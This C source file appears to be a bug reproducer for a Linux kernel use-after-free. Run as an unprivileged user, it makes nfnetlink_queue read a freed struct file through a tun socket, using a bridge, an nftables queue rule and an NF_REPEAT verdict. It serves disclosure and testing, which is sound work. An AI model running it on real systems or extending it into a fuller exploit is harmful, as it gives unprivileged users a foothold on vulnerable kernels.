// SPDX-License-Identifier: GPL-2.0
/*
 * tun: read of a freed struct file through the socket embedded in a tun file,
 * by an unprivileged user.
 *
 * tun_chr_open() sets tfile->socket.file = file and nothing ever clears it.
 * A frame written to the fd is charged to that socket, which therefore
 * outlives the fd, while the file is freed on close.  Whatever then follows
 * sk->sk_socket->file for that frame reads freed memory.
 *
 * nfnetlink_queue follows it when NFQA_CFG_F_UID_GID is set, and does so again
 * each time a queued frame gets an NF_REPEAT verdict.  So:
 *
 *   1. write one frame; it is queued    (file open: the owner uid is reported)
 *   2. close the fd and wait for the file to be freed
 *   3. NF_REPEAT                        (the freed file is read)
 *
 * Setup, in a private user and network namespace (so no privilege is needed):
 *
 *   /dev/net/tun = tap0 -> br0    bridge prerouting: queue
 *
 * The bridge family is needed because the IP receive path orphans the skb
 * before its hooks run.
 *
 * Run as any user.
 * Config: USER_NS TUN BRIDGE NF_TABLES_BRIDGE NFT_QUEUE
 * NETFILTER_NETLINK_QUEUE, plus KASAN and SLUB_RCU_DEBUG for the report
 * (struct file is SLAB_TYPESAFE_BY_RCU).
 *
 *   gcc -O2 -Wall -o tun_nfqueue_uaf tun_nfqueue_uaf.c && ./tun_nfqueue_uaf
 *
 * Expected: BUG: KASAN: slab-use-after-free in __nfqnl_enqueue_packet
 */
#define _GNU_SOURCE
#include <arpa/inet.h>
#include <errno.h>
#include <fcntl.h>
#include <sched.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <net/if.h>
#include <sys/ioctl.h>
#include <sys/socket.h>
#include <sys/time.h>
#include <linux/if_tun.h>
#include <linux/netlink.h>
#include <linux/rtnetlink.h>
#include <linux/netfilter.h>
#include <linux/netfilter_bridge.h>
#include <linux/netfilter/nfnetlink.h>
#include <linux/netfilter/nf_tables.h>
#include <linux/netfilter/nfnetlink_queue.h>

#define ETHERTYPE	0x88b5	/* IEEE 802 local experimental */

/* Exit status: 0 the freed file was read, 1 it was not, 2 setup failed. */
static void die(const char *what)
{
	perror(what);
	exit(2);
}

/* Minimal netlink: build messages in nlbuf, send them, check the acks. */
static char nlbuf[4096];
static int nllen;
static struct nlmsghdr *nlh;

/* Start a message; returns its zeroed fixed header of hdrlen bytes. */
static void *nl_msg(int type, int flags, int hdrlen)
{
	nlh = (void *)(nlbuf + nllen);
	memset(nlh, 0, NLMSG_SPACE(hdrlen));
	nlh->nlmsg_type = type;
	nlh->nlmsg_flags = NLM_F_REQUEST | flags;
	nlh->nlmsg_len = NLMSG_SPACE(hdrlen);
	nllen += NLMSG_SPACE(hdrlen);
	return NLMSG_DATA(nlh);
}

static struct nlattr *nl_attr(int type, const void *data, int len)
{
	struct nlattr *a = (void *)(nlbuf + nllen);

	memset(a, 0, NLA_HDRLEN + NLA_ALIGN(len));
	a->nla_type = type;
	a->nla_len = NLA_HDRLEN + len;
	memcpy(a + 1, data, len);
	nllen += NLA_ALIGN(a->nla_len);
	nlh->nlmsg_len = nlbuf + nllen - (char *)nlh;
	return a;
}

#define nl_str(type, s)		nl_attr(type, s, strlen(s) + 1)
#define nl_u32(type, v)		nl_attr(type, &(uint32_t){ v }, 4)
#define nl_nest(type)		nl_attr((type) | NLA_F_NESTED, "", 0)
#define nl_nest_end(a)		((a)->nla_len = nlbuf + nllen - (char *)(a))

static void nl_send(int fd, int acks, const char *what)
{
	char rx[4096];
	struct nlmsghdr *h;
	unsigned int n;
	ssize_t r;

	if (send(fd, nlbuf, nllen, 0) != nllen)
		die(what);
	nllen = 0;
	while (acks) {
		r = recv(fd, rx, sizeof(rx), 0);
		if (r < 0)
			die(what);
		n = r;
		for (h = (void *)rx; NLMSG_OK(h, n); h = NLMSG_NEXT(h, n)) {
			if (h->nlmsg_type != NLMSG_ERROR)
				continue;
			errno = -((struct nlmsgerr *)NLMSG_DATA(h))->error;
			if (errno)
				die(what);
			acks--;
		}
	}
}

/* ip link add NAME type KIND; ip link set NAME [master MASTER] up
 * With no KIND, only the second command.
 */
static void link_up(int rt, const char *name, const char *kind,
		    const char *master)
{
	struct ifinfomsg *ifi;
	struct nlattr *info;

	ifi = nl_msg(RTM_NEWLINK, NLM_F_ACK | (kind ? NLM_F_CREATE : 0),
		     sizeof(*ifi));
	ifi->ifi_flags = ifi->ifi_change = IFF_UP;
	nl_str(IFLA_IFNAME, name);
	if (master)
		nl_u32(IFLA_MASTER, if_nametoindex(master));
	if (kind) {
		info = nl_nest(IFLA_LINKINFO);
		nl_str(IFLA_INFO_KIND, kind);
		nl_nest_end(info);
	}
	nl_send(rt, 1, name);
}

/* Unregistering a net device makes the kernel call rcu_barrier(), which
 * returns once every pending RCU callback has run.  The delayed free of the
 * file is one of them (struct file is SLAB_TYPESAFE_BY_RCU, so KASAN only
 * poisons it from an RCU callback, with SLUB_RCU_DEBUG).
 */
static void wait_for_rcu_callbacks(int rt)
{
	link_up(rt, "rcu0", "bridge", NULL);
	nl_msg(RTM_DELLINK, NLM_F_ACK, sizeof(struct ifinfomsg));
	nl_str(IFLA_IFNAME, "rcu0");
	nl_send(rt, 1, "delete rcu0");
}

static struct nfgenmsg *nf_msg(int subsys, int type, int flags, int family)
{
	struct nfgenmsg *g = nl_msg(subsys << 8 | type, flags, sizeof(*g));

	g->nfgen_family = family;
	return g;
}

/* nft add table bridge t
 * nft add chain bridge t c '{ type filter hook HOOK priority 0; }'
 * nft add rule bridge t c queue num 0
 */
static void nft_queue_rule(int nf, int hook)
{
	const int f = NLM_F_CREATE | NLM_F_ACK;
	struct nlattr *a, *b, *c;

	nf_msg(0, NFNL_MSG_BATCH_BEGIN, 0, 0)->res_id = htons(NFNL_SUBSYS_NFTABLES);

	nf_msg(NFNL_SUBSYS_NFTABLES, NFT_MSG_NEWTABLE, f, NFPROTO_BRIDGE);
	nl_str(NFTA_TABLE_NAME, "t");

	nf_msg(NFNL_SUBSYS_NFTABLES, NFT_MSG_NEWCHAIN, f, NFPROTO_BRIDGE);
	nl_str(NFTA_CHAIN_TABLE, "t");
	nl_str(NFTA_CHAIN_NAME, "c");
	a = nl_nest(NFTA_CHAIN_HOOK);
	nl_u32(NFTA_HOOK_HOOKNUM, htonl(hook));
	nl_u32(NFTA_HOOK_PRIORITY, htonl(0));
	nl_nest_end(a);

	nf_msg(NFNL_SUBSYS_NFTABLES, NFT_MSG_NEWRULE, f, NFPROTO_BRIDGE);
	nl_str(NFTA_RULE_TABLE, "t");
	nl_str(NFTA_RULE_CHAIN, "c");
	a = nl_nest(NFTA_RULE_EXPRESSIONS);
	b = nl_nest(NFTA_LIST_ELEM);
	nl_str(NFTA_EXPR_NAME, "queue");
	c = nl_nest(NFTA_EXPR_DATA);
	nl_attr(NFTA_QUEUE_NUM, &(uint16_t){ htons(0) }, 2);
	nl_nest_end(c);
	nl_nest_end(b);
	nl_nest_end(a);

	nf_msg(0, NFNL_MSG_BATCH_END, 0, 0)->res_id = htons(NFNL_SUBSYS_NFTABLES);
	nl_send(nf, 3, "nftables queue rule");
}

/* Bind queue 0 and ask for the uid/gid of the socket that owns each packet.
 * That flag is what makes the kernel follow sk->sk_socket->file.
 */
static void nfq_bind(int nf)
{
	struct nfqnl_msg_config_cmd cmd = { .command = NFQNL_CFG_CMD_BIND };
	struct nfqnl_msg_config_params par = { .copy_mode = NFQNL_COPY_META };

	nf_msg(NFNL_SUBSYS_QUEUE, NFQNL_MSG_CONFIG, NLM_F_ACK, 0);
	nl_attr(NFQA_CFG_CMD, &cmd, sizeof(cmd));
	nl_attr(NFQA_CFG_PARAMS, &par, sizeof(par));
	nl_u32(NFQA_CFG_FLAGS, htonl(NFQA_CFG_F_UID_GID));
	nl_u32(NFQA_CFG_MASK, htonl(NFQA_CFG_F_UID_GID));
	nl_send(nf, 1, "bind the queue");
}

static void nfq_verdict(int nf, uint32_t id, int verdict)
{
	struct nfqnl_msg_verdict_hdr v = { htonl(verdict), htonl(id) };

	nf_msg(NFNL_SUBSYS_QUEUE, NFQNL_MSG_VERDICT, 0, 0);
	nl_attr(NFQA_VERDICT_HDR, &v, sizeof(v));
	nl_send(nf, 0, "verdict");
}

/* Wait until our frame is queued.  Returns its packet id; *uid is the uid the
 * kernel read through the owning socket's file, or -1 if it reported none.
 */
static uint32_t nfq_recv(int nf, int64_t *uid)
{
	struct nfqnl_msg_packet_hdr *ph;
	struct nlmsghdr *h;
	struct nlattr *a;
	char rx[4096];
	int n;

	for (;;) {
		n = recv(nf, rx, sizeof(rx), 0);
		h = (void *)rx;
		if (n < 0 ||
		    h->nlmsg_type != (NFNL_SUBSYS_QUEUE << 8 | NFQNL_MSG_PACKET))
			die("no packet from the queue");
		ph = NULL;
		*uid = -1;
		a = (void *)(rx + NLMSG_SPACE(sizeof(struct nfgenmsg)));
		for (; (char *)a < rx + n;
		     a = (void *)((char *)a + NLA_ALIGN(a->nla_len))) {
			if (a->nla_type == NFQA_PACKET_HDR)
				ph = (void *)(a + 1);
			else if (a->nla_type == NFQA_UID)
				*uid = ntohl(*(uint32_t *)(a + 1));
		}
		if (!ph)
			continue;
		if (ph->hw_protocol == htons(ETHERTYPE))
			return ntohl(ph->packet_id);
		/* not ours, e.g. IPv6 autoconfiguration: let it through */
		nfq_verdict(nf, ntohl(ph->packet_id), NF_ACCEPT);
	}
}

int main(void)
{
	/* a broadcast Ethernet frame */
	unsigned char frame[60] = {
		[0] = 0xff, 0xff, 0xff, 0xff, 0xff, 0xff,
		[6] = 0x02, 0x00, 0x00, 0x00, 0x00, 0x01,
		[12] = ETHERTYPE >> 8, ETHERTYPE & 0xff,
	};
	struct ifreq ifr = { .ifr_name = "tap0", .ifr_flags = IFF_TAP | IFF_NO_PI };
	struct timeval tmo = { .tv_sec = 2 };
	int rt, nf, fd;
	uint32_t id;
	int64_t uid;

	printf("running as uid %u\n", getuid());
	if (unshare(CLONE_NEWUSER | CLONE_NEWNET))
		die("unshare(CLONE_NEWUSER | CLONE_NEWNET)");
	rt = socket(AF_NETLINK, SOCK_RAW, NETLINK_ROUTE);
	nf = socket(AF_NETLINK, SOCK_RAW, NETLINK_NETFILTER);
	setsockopt(nf, SOL_SOCKET, SO_RCVTIMEO, &tmo, sizeof(tmo));

	/* Persistent, so that close() does not unregister the device: that
	 * would flush the queued frame.
	 */
	fd = open("/dev/net/tun", O_RDWR);
	if (fd < 0)
		die("/dev/net/tun");
	if (ioctl(fd, TUNSETIFF, &ifr) || ioctl(fd, TUNSETPERSIST, 1))
		die("TUNSETIFF");
	link_up(rt, "br0", "bridge", NULL);
	link_up(rt, "tap0", NULL, "br0");
	nft_queue_rule(nf, NF_BR_PRE_ROUTING);
	nfq_bind(nf);

	if (write(fd, frame, sizeof(frame)) != sizeof(frame))
		die("write the frame");

	id = nfq_recv(nf, &uid);
	printf("%s open:   frame queued, owner uid %lld\n", "tap0", (long long)uid);
	if (uid < 0) {
		fprintf(stderr, "no owner uid while the file is open: cannot test\n");
		return 2;
	}

	close(fd);
	wait_for_rcu_callbacks(rt);

	nfq_verdict(nf, id, NF_REPEAT);
	id = nfq_recv(nf, &uid);
	if (uid < 0)
		printf("%s closed: frame requeued, no owner uid (not vulnerable)\n",
		       "tap0");
	else
		printf("%s closed: frame requeued, owner uid %lld read from the freed file\n",
		       "tap0", (long long)uid);
	nfq_verdict(nf, id, NF_DROP);
	return uid < 0;
}
